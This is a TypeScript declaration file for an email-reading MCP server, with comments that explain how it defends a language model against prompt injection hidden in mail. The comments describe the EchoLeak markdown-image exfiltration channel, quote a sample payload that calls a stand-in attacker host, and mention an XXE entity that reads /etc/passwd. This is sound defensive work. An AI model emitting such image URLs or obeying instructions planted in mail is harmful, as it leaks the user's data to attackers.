// Typen zu imap-analyze.js (aus @ni-c/imap-mcp 0.9.0, MIT, siehe LICENSE-imap-mcp).
/**
 * Cap on a rendered message body. A single mail can carry megabytes of quoted
 * history; past this point it stops informing the model and starts crowding out
 * everything else in the context.
 */
export declare const MAX_BODY_CHARS = 50000;
export interface SecurityAssessment {
    /** Names of the injection shapes that matched, empty when none did. */
    suspicious: string[];
    /** Mixed-script words, a homoglyph-spoofing signal. Capped for brevity. */
    scriptMix: string[];
    auth: {
        spf: string;
        dkim: string;
        dmarc: string;
        /** authserv-id of the header the verdicts were read from. */
        authservId: string | undefined;
        /**
         * True when the header could not be attributed to the account's own
         * provider — in which case the sender may have written it.
         */
        forgeable: boolean;
    };
}
/**
 * Extracts readable text from HTML — and from the XML inside an OOXML or
 * OpenDocument attachment, which is the same problem with different tag names.
 *
 * Reused there rather than reimplemented, and that is a security decision, not
 * a tidiness one. The obvious `document.xml` reader is
 * `/<w:t[^>]*>([\s\S]*?)<\/w:t>/g` — which is the exact shape of the bug
 * recorded above this function: *n* start tokens each paying for a scan that
 * never finds its end. A `document.xml` of `'<w:t '` repeated 200 000 times is
 * a tiny, deflate-friendly ZIP entry. This walk is immune for the reason it was
 * written, so the second parser is the one not to write.
 *
 * It is also why nothing here parses XML properly. A real parser resolves
 * entities, and would hand a mail attachment billion-laughs expansion and an
 * `<!ENTITY … SYSTEM "file:///etc/passwd">` that reads a file. Those are not
 * defended against below; they are simply not implemented. `&lol9;` comes out
 * as six literal characters, and it must stay that way — reaching for
 * `fast-xml-parser` here would reintroduce all three at once.
 *
 * Deliberately not `mailparser`'s own `text` fallback: that keeps content the
 * recipient never sees. Anything hidden by inline CSS is a place to park an
 * instruction meant only for the model, so those elements are dropped before
 * the tags are stripped.
 *
 * `maxChars` overrides the input slice. The default suits a mail body; a
 * document part needs more, because OOXML spends most of its bytes on
 * formatting and the readable text is a small fraction of it.
 *
 * This is one pass over the input. The cursors below only ever move forward,
 * which is the property that makes the whole function linear no matter what the
 * sender writes: a start token that is never closed is answered once and then
 * never looked for again, instead of restarting a bounded scan at every
 * occurrence. Removal itself stays best effort — nested same-name tags end a
 * block early, elements hidden via a stylesheet class are not recognised at
 * all, and anything past the scan budget is left in place. That is acceptable
 * for the same reason it always was: nothing downstream trusts the stripping,
 * and the fencing in {@link wrapUntrusted} is what carries the weight.
 */
export declare function htmlToText(html: string, maxChars?: number): string;
/** An anchor a reader can follow, as {@link htmlToTextWithLinks} shows it. */
export interface ShownLink {
    /** The link text as the reader sees it, empty for an image-only link. */
    text: string;
    /** The destination, WHATWG-serialised and uncut. */
    destination: string;
}
export interface HtmlWithLinks {
    /** The text with each shown destination after its link text, in `<…>`. */
    text: string;
    /** The same text without destinations: exactly what {@link htmlToText} returns. */
    plain: string;
    /** Every destination that `text` shows. */
    links: ShownLink[];
}
/**
 * {@link htmlToText}, with the destination of every anchor whose scheme is in
 * `schemes` written after its text: `Accept offer <https://example.com/offer>`.
 *
 * Angle brackets rather than parentheses, as RFC 3986 appendix C recommends
 * for a URI in running text: `)` is legal inside one, `>` is not once the
 * destination is serialised. And never `[text](url)`, which a Markdown
 * renderer would turn back into text that hides where it points.
 *
 * Anchors inside removed or hidden elements are gone with them, as before.
 * A destination is shown only once, after its text, and not at all when the
 * text already says exactly it.
 */
export declare function htmlToTextWithLinks(html: string, schemes: ReadonlySet<string>, maxChars?: number): HtmlWithLinks;
export declare function decodeCharacterReferences(text: string): string;
/**
 * Removes the characters a human reader cannot see but the model can.
 *
 * Shared with the attachment code: a filename gets the same treatment as a
 * body, because it is rendered next to one and read with the same eyes.
 */
export declare function stripInvisible(input: string): string;
/**
 * The same characters, written out as escapes instead of removed.
 *
 * For the places where a string has to stay recognisable as the exact thing
 * that was asked for — a confirmation dialog, an audit line. Stripping alone
 * says "this is not what it looked like" and then shows something that looks
 * like an ordinary name; this shows which characters were in it, so a person
 * deciding whether to move mail into `Archive<U+202E>` can see that the folder is
 * not the `Archive` they know.
 */
export declare function escapeInvisible(input: string): string;
/**
 * Normalises text before it reaches the model: Unicode-folded, stripped of the
 * characters a human reader cannot see, auto-fetch markup defused, and
 * length-capped.
 *
 * The defusing belongs here, at the boundary, rather than at the call sites
 * that happen to render a body. Every string this function takes was written by
 * whoever sent the message, and a subject is as good a place to park
 * `![](https://attacker.example/p?s=)` as a body is — better, because a subject
 * is short, quoted back by the model constantly, and was landing in the JSON of
 * every listing untouched. NFKC runs first on purpose: a fullwidth `！［］（）`
 * subject folds *into* valid markdown image syntax, so defusing before
 * normalising would miss it.
 */
export declare function sanitizeText(input: string, maxChars?: number): string;
/**
 * Names of the injection shapes present in `text`.
 *
 * Runs in this process on text the sender wrote, up to a million characters
 * of it for an extracted document — after the parser child has exited, so no
 * timeout covers it. Every pattern above therefore has to be linear on a
 * hostile repetition of its own trigger, and `analyze.test.ts` times each one
 * on such input. A new pattern gets a line in that test before it gets a line
 * in the list.
 */
export declare function detectSuspicious(text: string): string[];
/**
 * Words that mix Latin with Cyrillic or Greek letters.
 *
 * `paypal` written with a Cyrillic \u0430 renders identically to the real
 * thing. NFKC does not fold those together — nothing does, they are genuinely
 * different letters — so the only defence is to point at the word and say so.
 */
export declare function detectScriptMix(text: string): string[];
export declare function parseAuthResults(header: string | undefined, trustedAuthservId?: string): SecurityAssessment['auth'];
/** Runs every signal over the rendered text plus the headers. */
export declare function assess(text: string, authHeader: string | undefined, trustedAuthservId?: string): SecurityAssessment;
/**
 * Neutralises the markup a rendering client would fetch on its own.
 *
 * This is the EchoLeak channel (CVE-2025-32711): the injected instruction tells
 * the model to put a URL in its answer, the client renders the answer as
 * markdown, and fetching the image ships whatever is in the query string to the
 * attacker. No click, no warning. Breaking the image syntax stops the automatic
 * fetch; the URL itself stays readable, because a human may well want to see
 * where it pointed.
 */
export declare function defuseAutoFetch(text: string): string;
/**
 * Wraps message content in a delimiter the message itself cannot forge, and
 * marks every line of it as untrusted.
 *
 * Three separate mechanisms, because each covers a different failure:
 *
 * - The **random nonce** in the markers cannot be reproduced by text written
 *   before this call happened, so a message cannot close the block early and
 *   continue in the server's voice.
 * - The **per-line prefix** is datamarking. A delimiter only signals provenance
 *   at the two edges; once the model is a hundred lines deep in a forwarded
 *   thread, nothing on the page still says "this is data". Research measures
 *   datamarking above plain delimiting for exactly that reason. Per line rather
 *   than per word keeps the cost at a few tokens per line instead of doubling
 *   the section, and leaves the text readable.
 * - The **reminder after the block** answers the recency effect: without it the
 *   last instruction-shaped sentence in the context is the attacker's.
 *
 * None of this is a guarantee. Measured, delimiting takes a typical model from
 * roughly 61% to 90% resistance — a real improvement and nowhere near a wall.
 * The load-bearing defence is that this server has no way to send mail.
 */
export declare function wrapUntrusted(body: string): string;
